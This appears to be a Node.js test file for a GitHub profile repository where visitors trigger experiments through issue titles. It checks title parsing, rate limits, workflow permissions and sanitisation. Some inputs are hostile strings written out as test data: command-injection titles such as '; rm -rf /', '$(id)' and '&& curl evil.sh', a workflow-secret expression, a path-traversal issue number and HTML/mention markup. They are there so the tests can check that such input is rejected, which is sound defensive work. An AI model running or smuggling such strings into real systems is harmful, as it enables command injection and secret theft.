// The promises that this profile makes. Each test names the one that it protects.
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { dirname, join, normalize } from 'node:path';
import { test } from 'node:test';
import { answer } from '../experiments/answer.mjs';
import { firstChange } from '../experiments/bench.mjs';
import { hear, limit, LIMITS } from '../experiments/hear.mjs';
import { counts, failing } from '../experiments/parse.mjs';
import { clean, say } from '../experiments/record.mjs';
import { plan, stretch } from '../profile/fall.mjs';
import { expected, resultOf } from '../profile/state.mjs';
const { parse } = createRequire(new URL('../profile/package.json', import.meta.url))('yaml');
const root = new URL('../', import.meta.url), text = (f) => readFileSync(new URL(f, root), 'utf8'), json = (f) => JSON.parse(text(f)), { experiments } = json('experiments/experiments.json'), X = Object.fromEntries(experiments.map((x) => [x.slug, x]));
const PAGES = ['README.md', ...readdirSync(new URL('questions/', root)).map((f) => `questions/${f}`)], WRITTEN = [...PAGES, 'bench/README.md', 'reproductions/invoices/README.md'];
/** A result in which everything does what the page says. */
const good = (slug) => ({ experiment: X[slug].id, commit: X[slug].commit, lines: X[slug].wrong.map((w) => w.line), at: '2026-12-21T05:00Z', written: { result: 'past', passed: 9, failed: 0, seconds: 1 }, wrong: X[slug].wrong.map((w) => ({ result: w.expect, passed: 8, failed: w.expect === 'past' ? 0 : 1, seconds: 1, ...(w.expect === 'past' ? {} : { by: ['a test'] }) })) });

test('only an exact issue title starts a run, and only its number survives', () => {
  const h = (t) => hear(t, experiments).ask;
  assert.equal(h('Run experiment 3'), 'run'); assert.equal(h('  run experiment 3 '), 'run'); assert.equal(h('Run experiment 10'), 'run'); assert.equal(h('Run experiment 99'), 'none'); assert.equal(hear('Run experiment 9', experiments.slice(0, 8)).ask, 'unknown');
  for (const t of ['Run experiment 3; rm -rf /', 'Run experiment $(id)', 'Run experiment ${{ secrets.X }}', 'Run experiment 3 https://github.com/evil/x', 'Please run experiment 3', 'Run experiment 33', 'Run experiment 100', 'Run experiment 1 0', 'Run experiment 0', '', 'Run experiment 3\nask=run', 'Run experiment 3\nlist=[1,2,3]', 'This is wrong']) assert.equal(h(t), 'none', t);
  assert.deepEqual(Object.keys(hear('Run experiment 3', experiments)), ['ask', 'experiment']);
});
test('the limits hold, cannot be dodged by renaming an issue, and fail closed', () => {
  const now = Date.parse('2026-12-23T12:00Z'), run = (number, actor = 'a', conclusion = 'success') => ({ number, actor, conclusion }), of = (runs, more = {}) => limit({ number: 1000, actor: 'a', history: { total: runs.length, runs }, earlier: null, now, ...more }).ask;
  assert.equal(of([]), 'run'); assert.equal(of([run(1), run(2)]), 'run'); assert.equal(of([run(1), run(2), run(3)]), 'enough');
  assert.equal(of([run(1), run(2), run(3, 'a', 'skipped')]), 'run', 'an ordinary issue does not count');
  assert.equal(of([run(1, 'a', null), run(2, 'a', null), run(3, 'a', null)]), 'enough', 'runs still in progress count');
  assert.equal(of([run(1001), run(1002), run(1003)]), 'run', 'of many at once, the first are served');
  assert.equal(of(Array.from({ length: LIMITS.everyonePerDay }, (_, i) => run(i, `p${i}`))), 'busy');
  assert.equal(limit({ number: 9, actor: 'a', history: null, earlier: null, now }).ask, 'busy', 'no answer from GitHub means no run');
  assert.equal(limit({ number: 900, actor: 'a', history: { total: 500, runs: Array.from({ length: 100 }, (_, i) => run(i, 'x', 'skipped')) }, earlier: null, now }).ask, 'busy', 'a flood cannot push old runs out of sight');
  assert.deepEqual(of([], { earlier: { issue: 7, at: '2026-12-23T11:30Z' } }), 'recent'); assert.equal(of([], { earlier: { issue: 7, at: '2026-12-23T10:30Z' } }), 'run');
});
test('the answer never repeats a visitor, and a surprise stays open', () => {
  const a = (more) => answer({ ask: 'run', experiment: '3', earlier: '', result: 'success', results: [good('provider')], experiments, ...more });
  assert.deepEqual([a().close, a().labels], [true, ['experiment-3', 'as-expected']]); assert.match(a().text, /change its AI provider/);
  const odd = good('provider'); odd.wrong[0] = { ...odd.wrong[0], result: 'past', failed: 0 }; assert.deepEqual([a({ results: [odd] }).close, a({ results: [odd] }).labels[1]], [false, 'look-at-this']);
  assert.equal(a({ results: [], result: 'failure' }).close, false); assert.equal(a({ results: [], result: 'cancelled' }).close, true); assert.doesNotMatch(a({ ask: 'recent', earlier: '7 @everyone' }).text, /@/);
});
// What the workflows may be. These fail if someone later gives the visitor's path more than it has now.
const flows = Object.fromEntries(readdirSync(new URL('.github/workflows/', root)).map((f) => [f, parse(text(`.github/workflows/${f}`))])), steps = (w) => Object.values(w.jobs).flatMap((j) => j.steps ?? []);
test('no workflow that a visitor can start is able to change this repository', () => {
  const OWNERS = new Set(['schedule', 'workflow_dispatch', 'push', 'workflow_call']);
  for (const [f, w] of Object.entries(flows)) {
    const on = Object.keys(typeof w.on === 'string' ? { [w.on]: 1 } : w.on), visitors = on.some((e) => !OWNERS.has(e));
    assert.ok(!on.some((e) => /^pull_request|workflow_run/.test(e)), `${f}: code from a fork must never run here`); assert.ok(w.permissions && Object.values(w.permissions).every((v) => v === 'read'), `${f}: starts with read access at most`);
    for (const [name, j] of Object.entries(w.jobs)) if (visitors) { assert.ok(j.permissions, `${f} ${name}`); assert.deepEqual(Object.entries(j.permissions).filter(([k, v]) => v !== 'read' && k !== 'issues'), [], `${f} ${name}`); }
  }
  assert.deepEqual(Object.keys(flows['visitor.yml'].on), ['issues']);
  assert.deepEqual(Object.entries(flows).flatMap(([f, w]) => Object.entries(w.jobs).filter(([, j]) => j.permissions?.contents === 'write').map(([n]) => `${f} ${n}`)), ['record.yml record']); assert.match(flows['record.yml'].jobs.record.if, /refs\/heads\/main/);
});
test('the jobs that run other code have no write access, no secrets and no visitor text', () => {
  for (const { run } of [flows['experiment.yml'].jobs, flows['bench.yml'].jobs]) { assert.deepEqual(run.permissions, { contents: 'read' }); assert.ok(run['timeout-minutes'] <= 30); }
  for (const [f, w] of Object.entries(flows)) for (const s of steps(w)) {
    assert.doesNotMatch(JSON.stringify(s), /secrets\./, f); assert.doesNotMatch(s.run ?? '', /\$\{\{/, `${f}: no expression inside a command`); assert.doesNotMatch(s.uses ?? '', /cache/, `${f}: no cache, so nothing can be poisoned`);
    if (s.uses && !s.uses.startsWith('./')) assert.match(s.uses, /@[0-9a-f]{40}$/, `${f}: ${s.uses} is not pinned`);
    if (/checkout/.test(s.uses ?? '')) assert.equal(s.with['persist-credentials'], false, f);
    if (/setup-node/.test(s.uses ?? '')) assert.equal(s.with['package-manager-cache'], false, f);
  }
  assert.doesNotMatch(JSON.stringify(flows), /event\.issue\.body|event\.comment|pull_request_target/);
});
test('the results of each test runner are read correctly', () => {
  assert.deepEqual(counts('ℹ tests 9\nℹ pass 7\nℹ fail 2'), { passed: 7, failed: 2 }); assert.deepEqual(counts('test result: ok. 25 passed; 0 failed;\ntest result: FAILED. 0 passed; 1 failed;'), { passed: 25, failed: 1 });
  assert.deepEqual(counts('      Tests  1 failed | 20 passed (21)'), { passed: 20, failed: 1 }); assert.deepEqual(counts('nothing'), { passed: null, failed: null }); assert.ok(Array.isArray(failing('nothing')));
});
test('a result file cannot smuggle anything into the record', () => {
  const r = clean({ experiment: 3, repo: 'evil/x', commit: 'bad', at: '1999', written: { result: 'past', passed: '<b>', failed: -1, note: 'x' }, wrong: [{ result: 'caught', failed: 1, by: ['<img src=x> @everyone `x` [a](b)', 7] }, 'no'] }, experiments, { now: new Date('2026-12-23T12:00Z') });
  assert.deepEqual([r.commit, r.at, r.written, r.wrong], [X.provider.commit, '2026-12-23T12:00Z', { result: 'past', passed: null, failed: null, seconds: null }, []]);
  const { by } = clean({ experiment: 3, written: null, wrong: [{ result: 'caught', by: ['<img src=x> @everyone `x` [a](b) | c'] }] }, experiments).wrong[0]; assert.doesNotMatch(by[0], /[<>@`[\]|]/); assert.equal(clean({ experiment: 99 }, experiments), null); assert.equal(clean(null, experiments), null);
  assert.match(say({ experiment: 3, written: { result: 'caught', passed: 1, failed: 4 }, wrong: [] }, X.provider), /failed as written.*stays open/s);
});
test('a page is drawn only from a run that did what the page says, with these lines and at this commit', () => {
  const x = X.cent, a = good('cent'), b = { ...a, at: '2026-12-28T05:00Z' };
  assert.equal(resultOf(x, { runs: [a, b] }).at, b.at); assert.equal(resultOf(x, { runs: [a, { ...b, written: { result: 'caught', passed: 4, failed: 1 } }] }).at, a.at, 'the page keeps the last good run, and its date');
  for (const no of [{ ...a, wrong: a.wrong.slice(1) }, { ...a, commit: 'f'.repeat(40) }, { ...a, lines: ['x'] }, { ...a, wrong: a.wrong.map((w) => ({ ...w, result: 'broken' })) }]) assert.equal(resultOf(x, { runs: [no] }), null);
  assert.equal(expected(null, x), false);
});
test('every experiment on the page was run on GitHub, and every test that caught a line has a link', () => {
  const record = json('record/runs.json'), all = WRITTEN.map(text).join('\n');
  for (const x of experiments) { const r = resultOf(x, record); if (!r && !all.includes(`| ${x.id} | ${x.question} |`)) continue; assert.ok(r, x.slug); assert.match(r.url, /^https:\/\/github\.com\/rkendel1\/github-cover\/actions\/runs\/\d+$/); assert.ok(all.includes(r.url), `${x.slug}: the page links to its run`); for (const w of r.wrong) for (const n of w.by ?? []) assert.ok(x.tests[n], `${x.slug}: ${n}`); }
});
test('the cent: 375.73 is right, 375.75 is the broken result, and both are in the table', () => {
  const rows = text('record/cells.csv').trim().split('\n').slice(1), k2 = rows.find((r) => r.startsWith('Orders,K2,')), r = resultOf(X.cent, json('record/runs.json')); assert.equal(k2, 'Orders,K2,changed,375.73,375.75,375,H2+I2+J2');
  assert.deepEqual([rows.length, rows.filter((l) => l.split(',')[2] === 'changed').length], [r.written.measured[1], r.written.measured[1] - r.wrong[0].measured[0]]); assert.match(text('README.md'), /holds 375\.73\. With this line it comes to 375\.75/); assert.match(text('questions/cent.md'), /workbook has 375\.73, and the engine gets 375\.73/);
});
test('every repository is on the wall once, lands on one question, and is listed there with its own numbers', () => {
  const work = json('profile/work.json'), made = json('record/work.json').repositories, names = work.questions.flatMap((q) => Object.keys(q.repositories)), page = text('questions/work.md');
  assert.equal(new Set(names).size, names.length); assert.deepEqual(Object.keys(made).sort(), [...names].sort()); assert.match(text('README.md'), new RegExp(`${names.length} public repositories`)); assert.ok(names.includes(work.questions[0].quote[0]));
  for (const q of work.questions) { assert.ok(q.repositories[q.quote[0]], `${q.id}: the quotation is from one of its own`); assert.ok(text('README.md').includes(`fell-${q.id}-light-wide.svg`)); for (const [name, [started]] of Object.entries(q.repositories)) { assert.match(started, /^2026-(0[89]|1[0-2])-\d\d$/, name); assert.ok(made[name].last >= '2026-08', name); assert.match(page, new RegExp(`/${name}\\) .+ ${made[name].commits.toLocaleString('en-US')} commit`), name); assert.equal(page.split(`\n- [**${name}**](https://github.com/rkendel1/${name}) `).length - 1, 1, name); } }
  for (const v of Object.values(made)) assert.equal(v.person + v.agent + v.other, v.commits);
});
test('a brick leaves one picture and enters the next at the same moment, speed and place', () => {
  const work = json('profile/work.json'), made = json('record/work.json');
  for (const narrow of [false, true]) {
    const P = plan(work, made, narrow), of = (b, from, to) => stretch(b, from, to), near = (a, b, m) => assert.ok(Math.abs(a - b) < 1e-6, `${m}: ${a} ${b}`);
    for (const b of P.bricks) {
      assert.ok(b.x >= 0 && b.x + P.w <= P.W && b.lx >= P.left && b.lx + P.w <= P.W + 1, b.name); assert.ok(b.ly >= 0 && b.ly + P.h < P.strips[b.q].H, b.name);
      let edge = P.hero - b.y; const wall = of(b, 0, edge); near(wall.ta, 0, b.name); for (const s of P.strips.slice(0, b.q)) { const m = of(b, s.top - b.y, s.top + s.H - b.y); near(m.ta, of(b, 0, edge).tb, `${b.name} enters ${s.id}`); edge = s.top + s.H - b.y; near(m.xb, of(b, 0, edge).xb, b.name); }
      near(of(b, 0, P.strips[b.q].top + b.ly - b.y).tb, b.T, `${b.name} lands`);
    }
    assert.ok(P.end < 9, 'it is over in nine seconds');
  }
  for (const f of readdirSync(new URL('assets/', root)).filter((n) => /^(wall|fell)/.test(n))) { const s = text(`assets/${f}`); assert.match(s, /prefers-reduced-motion:no-preference/, f); assert.doesNotMatch(s, /infinite/, f); }
});
test('the bench holds exact copies, unless somebody is trying something', () => { for (const x of experiments.filter((e) => e.bench)) { const b = readFileSync(new URL(`bench/${x.bench}`, root)); assert.equal(createHash('sha256').update(b).digest('hex'), x.sha256, x.bench); assert.ok(b.toString().split('\n')[x.at - 1].includes(x.line)); } assert.deepEqual(firstChange('a\nb', 'a\nc'), { line: 2, was: 'b', now: 'c' }); });
test('every link inside the repository leads somewhere, and every heading that is linked exists', () => {
  const slug = (h) => h.toLowerCase().replace(/<[^>]+>/g, '').replace(/[^\p{L}\p{N}\s_-]/gu, '').trim().replace(/\s/g, '-');
  for (const f of WRITTEN) for (const [, a, b, c] of text(f).matchAll(/\]\(([^)\s]+)\)|href="([^"]+)"|srcset="([^"]+)"/g)) {
    const to = a ?? b ?? c; if (/^https?:/.test(to)) continue; const [path, hash] = to.split('#'), file = path ? normalize(join(dirname(f), path)) : f; assert.ok(existsSync(new URL(file, root)), `${f} → ${to}`);
    if (hash && /\.md$/.test(file)) assert.ok([...text(file).matchAll(/^#+ (.+)$/gm)].some((h) => slug(h[1]) === hash), `${f} → ${to}`);
    if (/^L\d+$/.test(hash ?? '')) assert.ok(text(file).split('\n').length >= +hash.slice(1), `${f} → ${to}`);
  }
});
test('every page says what is implemented, tested, observed, reproduced and not established', () => { for (const f of PAGES.filter((p) => !/README|private|check|work/.test(p))) for (const w of ['Implemented', 'Tested', 'Observed', 'Independently reproduced', 'Not established']) assert.ok(text(f).includes(`| **${w}** |`), `${f}: ${w}`); });
test('links to code in other repositories always name a commit', () => { for (const f of WRITTEN) assert.doesNotMatch(text(f).replace(/github\.com\/rkendel1\/github-cover\/\S+/g, ''), /github\.com\/[\w.-]+\/[\w.-]+\/blob\/(?![0-9a-f]{40}\/)/, f); });
test('no page holds an address or a key, and drawings load nothing', () => { for (const f of WRITTEN) assert.doesNotMatch(text(f), /[\w.]+@[\w-]+\.(?:com|dev|io)|gh[pos]_\w{20}|\bsk-\w{16}/, f); for (const f of readdirSync(new URL('assets/', root))) assert.doesNotMatch(text(`assets/${f}`), /<script|@import|href="http|url\(http|<foreignObject/, f); });
test('the profile speaks in the first person only in sentences that Randy Kendel wrote', () => {
  const written = ["I'm Randy Kendel. I founded [Boundry](https://boundry.company), and I build systems that turn intent into working software.", 'Cross-examine me.'];
  for (const f of WRITTEN) { let t = text(f); for (const w of [...written, ...json('profile/work.json').questions.flatMap((q) => Object.keys(q.repositories))]) t = t.replaceAll(w, ''); t = t.replace(/```[\s\S]*?```/g, '').replace(/`[^`\n]*`/g, '').replace(/(?:href="|\()(?:#|https?:|\.\.?\/)[^)"\s]+/g, ''); assert.deepEqual(t.match(/.{0,40}\b(?:I|I['’](?:m|ve|d|ll)|me|my|mine|myself)\b.{0,40}/g), null, f); }
});

// The visitor's path from issue to answer, against a stand-in for GitHub. On GitHub it can only run from the default branch.
test('rehearsal: from a stranger\'s issue to the answer, with nothing written but that', async () => {
  const calls = [], runs = [], labelled = []; const day = (h) => new Date(Date.now() - h * 3600_000).toISOString();
  const server = createServer((req, res) => {
    let body = ''; req.on('data', (d) => { body += d; }); req.on('end', () => {
      const u = new URL(req.url, 'http://x'); calls.push([req.method, u.pathname, body && JSON.parse(body)]);
      const reply = u.pathname.endsWith('/runs') ? { total_count: runs.length, workflow_runs: runs } : u.pathname.endsWith('/issues') ? labelled.filter((i) => u.searchParams.get('labels') === i.label) : {};
      res.end(JSON.stringify(reply));
    });
  });
  await new Promise((ok) => server.listen(0, '127.0.0.1', ok));
  const dir = mkdtempSync(join(tmpdir(), 'visitor-')), root = new URL('../', import.meta.url), env = { PATH: process.env.PATH, GH_TOKEN: 'x', GITHUB_REPOSITORY: 'a/b', GITHUB_SERVER_URL: 'https://github.com', GITHUB_RUN_ID: '5', GITHUB_API_URL: `http://127.0.0.1:${server.address().port}`, GITHUB_RUN_NUMBER: '50', GITHUB_EVENT_PATH: join(dir, 'event.json') };
  const node = (args, more = {}) => new Promise((ok, no) => execFile(process.execPath, args, { cwd: root, env: { ...env, ...more } }, (e, out, err) => (e ? no(new Error(err)) : ok(out))));
  const open = async (title, login = 'stranger') => { writeFileSync(env.GITHUB_EVENT_PATH, JSON.stringify({ issue: { number: 12, title, body: 'experiment: 1; $(id)', user: { login } } })); return Object.fromEntries((await node(['experiments/hear.mjs'])).trim().split('\n').map((l) => l.split(/=(.*)/s).slice(0, 2))); };
  const finish = async (h, result) => { calls.length = 0; const out = join(dir, 'r'); rmSync(out, { recursive: true, force: true }); mkdirSync(out); if (result) writeFileSync(join(out, 'x.json'), JSON.stringify(result)); await node(['experiments/answer.mjs', out], { ASK: h.ask, EXPERIMENT: h.experiment, EARLIER: h.earlier, RESULT: result ? 'success' : 'skipped', ISSUE: '12' }); return calls; };
  try {
    let h = await open('Run experiment 6'); assert.deepEqual([h.ask, h.list], ['run', JSON.stringify([{ id: 6, question: X.quotation.question }])]); assert.ok(calls.every(([m]) => m === 'GET'));
    let sent = await finish(h, { ...good('quotation'), repo: 'evil/x', note: '@everyone' });
    assert.deepEqual(sent.map(([m, p]) => `${m} ${p}`), ['POST /repos/a/b/issues/12/comments', 'POST /repos/a/b/issues/12/labels', 'PATCH /repos/a/b/issues/12']); assert.match(sent[0][2].body, /Can a made-up quotation/); assert.doesNotMatch(sent[0][2].body, /everyone|evil/); assert.deepEqual(sent[1][2].labels, ['experiment-6', 'as-expected']);
    sent = await finish(h, { ...good('quotation'), written: { result: 'caught', passed: 190, failed: 5, seconds: 9 } }); assert.equal(sent.length, 2, 'a surprise is not closed'); assert.deepEqual(sent[1][2].labels, ['experiment-6', 'look-at-this']);
    labelled.push({ number: 11, created_at: day(0.2), label: 'experiment-6' }); h = await open('Run experiment 6'); assert.deepEqual([h.ask, h.earlier, h.list], ['recent', '11', '[]']); assert.match((await finish(h))[0][2].body, /#11/);
    for (let i = 1; i <= 3; i++) runs.push({ run_number: i, actor: { login: 'stranger' }, conclusion: 'success' });
    assert.equal((await open('Run experiment 5')).ask, 'enough'); assert.equal((await open('Run experiment 5', 'someone-else')).ask, 'run');
    assert.equal((await open('Run experiment 5 && curl evil.sh')).ask, 'none');
  } finally { server.close(); }
  await assert.rejects(node(['experiments/answer.mjs', dir], { ASK: 'run', EXPERIMENT: '6', ISSUE: '12/../../x' }), /not an issue/);
  { const out = await node(['experiments/hear.mjs'], { GITHUB_EVENT_PATH: (writeFileSync(env.GITHUB_EVENT_PATH, JSON.stringify({ issue: { title: 'Run experiment 5', user: { login: 'a' } } })), env.GITHUB_EVENT_PATH) }); assert.match(out, /ask=busy/, 'when GitHub does not answer, nothing runs'); }
  rmSync(dir, { recursive: true, force: true });
});
